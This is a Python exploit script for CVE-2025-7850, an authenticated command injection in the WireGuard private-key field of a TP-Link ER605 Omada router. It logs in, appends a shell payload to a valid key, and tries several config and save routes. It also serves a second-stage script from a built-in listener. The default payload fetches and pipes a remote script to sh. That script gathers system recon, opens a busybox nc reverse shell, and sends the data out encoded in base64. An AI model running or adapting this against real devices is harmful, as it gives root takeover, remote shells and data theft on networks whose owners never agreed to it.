#!/usr/bin/env python3
"""05_cve_2025_7850.py — authenticated WireGuard-key command injection driver.

Facts: post-auth Omada portal, WireGuard private-key field, root RCE (CVSS 9.3 AV:A).
Fixed ER605 2.3.1 Build 20251015 Rel.78291. No public PoC: endpoints vary by build.
Endpoint paths below are lab-verify candidates; every response is printed for manual fallback.

The injected value starts with a syntactically valid 32-byte base64 WireGuard key
(generated per run, or --key-prefix) so the interface parser keeps a usable key,
then appends `;payload;`. Some builds need an explicit Save/Apply after the set
request; --apply also posts the candidate save routes (and says so if none answer).

Usage (lab-confirm the schema first; see --list):
  python3 05_cve_2025_7850.py --base https://192.168.0.1 --user admin --pass admin \
      --callback-ip 10.13.37.20 --listen --apply
  # if no callback: open the VPN page and press Save, or paste the printed payload.

The default payload fetches http://<callback>/p.sh. Listener serves it and logs hits.
Exit codes: 0 request sent, 2 login failed, 3 no candidate accepted (paste manually).
"""
import argparse, base64, http.cookiejar, os, re, ssl, sys, threading, time
import urllib.error, urllib.parse, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

UA = "Mozilla/5.0 (X11; Linux x86_64) er605-7850/1.0"
LOGIN_PATHS = ["/cgi-bin/luci/", "/"]
PAGES = ["/admin/vpn/wireguard", "/admin/network/wireguard", "/admin/vpn/wireguard/config",
         "/admin/network/wireguard/config"]
SETS = ["/admin/vpn/wireguard/set", "/admin/vpn/wireguard/config/set",
        "/admin/network/wireguard/set", "/admin/network/wireguard/config/set"]
SAVES = ["/admin/vpn/wireguard/save", "/admin/network/wireguard/save"]
SCRIPT = """#!/bin/sh
(id; uname -a; cat /proc/cmdline) > /tmp/.s 2>/dev/null
(busybox nc {ip} {port} -e /bin/sh &) 2>/dev/null || \
  wget -qO- "http://{ip}:{port}/beacon?uid=$(id -u)" >/dev/null 2>&1
wget -qO- "http://{ip}:{port}/done?data=$(cat /tmp/.s | base64 -w0)" >/dev/null 2>&1
"""


class Listener(BaseHTTPRequestHandler):
    def do_GET(self):
        when = time.strftime("%H:%M:%S")
        print(f"[cb {when}] {self.client_address[0]} GET {self.path}")
        if self.path.startswith("/p.sh"):
            body = SCRIPT.format(ip=ARGS.callback_ip, port=ARGS.listen_port).encode()
            ctype = "text/x-shellscript"
        elif self.path.startswith("/done"):
            body = b"ok"
            ctype = "text/plain"
            q = urllib.parse.urlparse(self.path).query
            b64 = urllib.parse.parse_qs(q).get("data", [""])[0]
            if b64:
                import base64
                print("[cb] --- remote recon ---")
                print(base64.b64decode(b64).decode("utf-8", "replace"))
                print("[cb] --------------------")
        else:
            body = b"?"
            ctype = "text/plain"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        return


class Session:
    def __init__(self):
        cj = http.cookiejar.CookieJar()
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.op = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
        self.stok = ""
        self.ok = False

    def req(self, path, data=None, timeout=8):
        url = urllib.parse.urljoin(ARGS.base, path)
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        r = urllib.request.Request(url, data=body,
                                   headers={"User-Agent": UA,
                                            "Content-Type": "application/x-www-form-urlencoded"})
        with self.op.open(r, timeout=timeout) as resp:
            return resp.status, resp.geturl(), resp.read(16384)

    def login(self):
        for p in LOGIN_PATHS:
            try:
                st, final, body = self.req(p, {"username": ARGS.user, "password": ARGS.pw})
            except Exception as e:
                print(f"  [{p}] ERR {e}")
                continue
            hay = " ".join([final, body.decode("utf-8", "replace")])
            m = re.search(r"stok[=/]([A-Za-z0-9]+)", hay)
            print(f"  [{p}] {st} stok={'yes' if m else 'no'}")
            if m:
                self.stok, self.ok = m.group(1), True
                return True

    def get(self, path):
        st, final, body = self.req(self.wrap(path))
        return st, body

    def post(self, path, data):
        return self.req(self.wrap(path), data)

    def wrap(self, path):
        if self.stok:
            return f"/cgi-bin/luci/;stok={self.stok}{path}"
        return path


def do_list(s):
    print("[*] candidate VPN pages (200 + 'wireguard'/'privatekey' = likely schema):")
    for p in PAGES:
        try:
            st, body = s.get(p)
        except Exception as e:
            print(f"  {p:<42} ERR {e}")
            continue
        hit = b"wireguard" in body.lower() or b"privatekey" in body.lower()
        print(f"  {p:<42} {st} len={len(body)} schema={'YES' if hit else 'no'}")
        if hit:
            keys = sorted(set(re.findall(rb'name="([^"]+)"', body)))[:25]
            print(f"    fields: {[k.decode('utf-8', 'replace') for k in keys]}")


def do_apply(s, payload):
    forms = [
        {"iface": "wg0", "proto": "wireguard", "privatekey": payload, "port": "51820",
         "address": "10.99.0.2/24", "mtu": "1420", "peer": "", "publickey": "", "endpoint": ""},
        {"name": "wg0", "type": "wireguard", "private_key": payload, "listen_port": "51820",
         "ipaddr": "10.99.0.2/24"},
    ]
    accepted = []
    for path in SETS:
        for i, form in enumerate(forms):
            try:
                st, final, body = s.post(path, form)
            except Exception as e:
                print(f"  [{path} form{i}] ERR {e}")
                continue
            print(f"  [{path} form{i}] {st} body={body[:120]!r}")
            # 404/405 mean the route guard was a miss, not an accept; only 2xx/3xx
            # (redirect back into the UI) count as a candidate.
            if 200 <= st < 400 and st not in (404, 405):
                accepted.append(f"{path} form{i}")
    return accepted


def make_key_prefix(supplied: str) -> str:
    """Return a 44-char base64 WireGuard key (generated) or the validated user value."""
    if not supplied:
        return base64.b64encode(os.urandom(32)).decode()
    try:
        raw = base64.b64decode(supplied, validate=True)
        if len(raw) != 32:
            print(f"[!] --key-prefix decodes to {len(raw)} bytes; WireGuard keys are 32")
    except Exception as e:
        print(f"[!] --key-prefix is not valid base64 ({e}); using it verbatim")
    return supplied


def do_save(s):
    """Some builds persist only on an explicit save/commit route; try the likely ones."""
    print("[*] candidate save/commit routes:")
    for path in SAVES:
        for form in ({"action": "save"}, {}):
            try:
                st, final, body = s.post(path, form)
            except Exception as e:
                print(f"  [{path}] ERR {e}")
                continue
            print(f"  [{path}] save {st} body={body[:80]!r}")


def listener():
    srv = ThreadingHTTPServer(("0.0.0.0", ARGS.listen_port), Listener)
    print(f"[*] listener http://0.0.0.0:{ARGS.listen_port}/p.sh")
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main():
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--user", required=True)
    ap.add_argument("--pass", dest="pw", required=True)
    ap.add_argument("--callback-ip", required=True)
    ap.add_argument("--listen-port", type=int, default=8000)
    ap.add_argument("--payload", default="",
                    help="shell command payload; the generated key prefix is prepended")
    ap.add_argument("--key-prefix", default="",
                    help="valid base64 32-byte key to precede the payload (default: random)")
    ap.add_argument("--list", action="store_true")
    ap.add_argument("--apply", action="store_true")
    ap.add_argument("--listen", action="store_true")
    ARGS = ap.parse_args()
    ARGS.key_prefix = make_key_prefix(ARGS.key_prefix)
    if not ARGS.payload:
        ARGS.payload = f"wget -qO- http://{ARGS.callback_ip}:{ARGS.listen_port}/p.sh|sh;"
    ARGS.payload = f"{ARGS.key_prefix};{ARGS.payload.rstrip(';')};"
    print(f"[*] injected key: {ARGS.payload}")
    if ARGS.listen:
        listener()
    s = Session()
    if not s.login():
        print("[-] login failed; verify credentials/portal path")
        sys.exit(2)
    if ARGS.list or ARGS.apply:
        do_list(s)
    if ARGS.apply:
        accepted = do_apply(s, ARGS.payload)
        if accepted:
            print(f"[*] candidate routes accepted: {', '.join(accepted)}")
            do_save(s)
        print(f"[*] apply requests sent={'yes' if accepted else 'no'}; watch the listener/callback")
        print("[*] if the callback is silent, open the VPN page and press Save/Apply, "
              "or paste the printed payload by hand")
        if not accepted:
            sys.exit(3)
    if ARGS.listen:
        print("[*] Ctrl-C to stop")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            pass


if __name__ == "__main__":
    main()

